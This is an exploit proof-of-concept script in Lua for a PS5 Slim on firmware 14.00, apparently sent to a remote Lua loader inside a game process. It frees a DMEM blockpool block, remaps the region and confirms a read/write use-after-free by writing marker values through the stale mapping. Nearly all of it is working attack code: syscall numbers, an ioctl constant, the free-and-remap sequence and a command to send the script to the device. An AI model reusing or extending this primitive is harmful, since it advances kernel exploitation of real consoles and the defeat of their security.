-- F1-B write-through proof (remote_lua_loader, PS5 Slim 14.00, game process).
--
-- Alias reconfirmed twice (S reads slot2's 0xC0.. marker). This proves BIDIRECTIONAL sharing: write a
-- distinct value through the STALE S PTE, read it back at the live slot2 VA (S+2*BLK). Match => one shared
-- physical page, i.e. a true R/W UAF over a freed DMEM block (not a coincidental stale read).
--
-- NOTE: 64-bit values collapse to doubles under LuaJIT -> never compare full qwords numerically. Marker
-- detection uses the HIGH dword only (exact, and dodges the consistent low-byte-zero artifact).
-- Run: python3 send_lua.py 192.168.48.93 9026 bp_alias4.lua

syscall.resolve({
  getpid = 20, close = 6, ioctl = 0x36, mmap = 0x1dd, write = 4, read = 3,
  socketpair = 135, madvise = 75, blockpool_open = 0x28d, blockpool_map = 0x28e, blockpool_unmap = 0x28f,
})

local MAP_SHARED, PROT_MMAP = 1, 0x33
local AF_UNIX, SOCK_STREAM = 1, 1
local BP_EXPAND = 0xc020a801
local N, BLK, GPUVA_HI = 0x200000, 0x10000, 0x5000000000

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function hexq(v) return string.format("0x%x", v) end

local SV = memory.alloc(8); zero(SV, 8)
local function sv0() return num(memory.read_dword(SV)) end
local function sv1() return num(memory.read_dword(SV + 4)) end
local SRC = memory.alloc(8)
local function wmark(addr, q) memory.write_qword(SRC, q); syscall.write(sv0(), SRC, 8); return num(syscall.read(sv1(), addr, 8)) == 8 end
-- returns (hi_dword, lo_dword) read fault-safely from addr, or nil on EFAULT
local RB = memory.alloc(8)
local function rmark2(addr)
  if num(syscall.write(sv0(), addr, 8)) ~= 8 then return nil end
  zero(RB, 8); syscall.read(sv1(), RB, 8)
  return num(memory.read_dword(RB + 4)), num(memory.read_dword(RB))
end
local function bind(va) return num(syscall.blockpool_map(va, BLK, 3, 3, 0)) end

function main()
  print("[A4] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  if num(syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, SV)) ~= 0 then print("[A4] socketpair FAIL"); return end

  local bfd = num(syscall.blockpool_open(0))
  local xp = memory.alloc(0x20); zero(xp, 0x20)
  memory.write_qword(xp + 0x00, N); memory.write_qword(xp + 0x10, GPUVA_HI)
  syscall.ioctl(bfd, BP_EXPAND, xp)
  local S = num(syscall.mmap(0, N, PROT_MMAP, MAP_SHARED, bfd, 0))
  print(string.format("[A4] bp_fd=%d S=%s", bfd, hexq(S)))
  if not (S > 0 and S < 0x800000000000) then print("[A4] mmap FAIL"); return end

  bind(S); bind(S + BLK)
  wmark(S, 0xA0A0A0A0A0A0A0A0); wmark(S + BLK, 0xB0B0B0B0B0B0B0B0)
  syscall.madvise(S + BLK, BLK, 1)
  syscall.blockpool_unmap(S + BLK, BLK, 0)
  bind(S + 2 * BLK)
  wmark(S + 2 * BLK, 0xC0C0C0C0C0C0C0C0)

  local sh = rmark2(S)
  print(string.format("[A4] ALIAS: S.hi=%s (slot2 marker hi=0xc0c0c0c0) => %s", hexq(sh or -1), sh == 0xC0C0C0C0 and "UAF ALIAS CONFIRMED" or "no alias"))

  -- write-through: distinct value via stale S, observe at live slot2 VA
  wmark(S, 0xDEADBEEF11223344)
  local bh, bl = rmark2(S + 2 * BLK)
  print(string.format("[A4] WRITE-THROUGH: S+2*BLK.hi=%s lo=%s => %s", hexq(bh or -1), hexq(bl or -1),
    bh == 0xDEADBEEF and "SAME PHYS PAGE — bidirectional R/W UAF CONFIRMED" or "NOT shared"))

  syscall.close(bfd)
  print("[A4] done")
end

main()
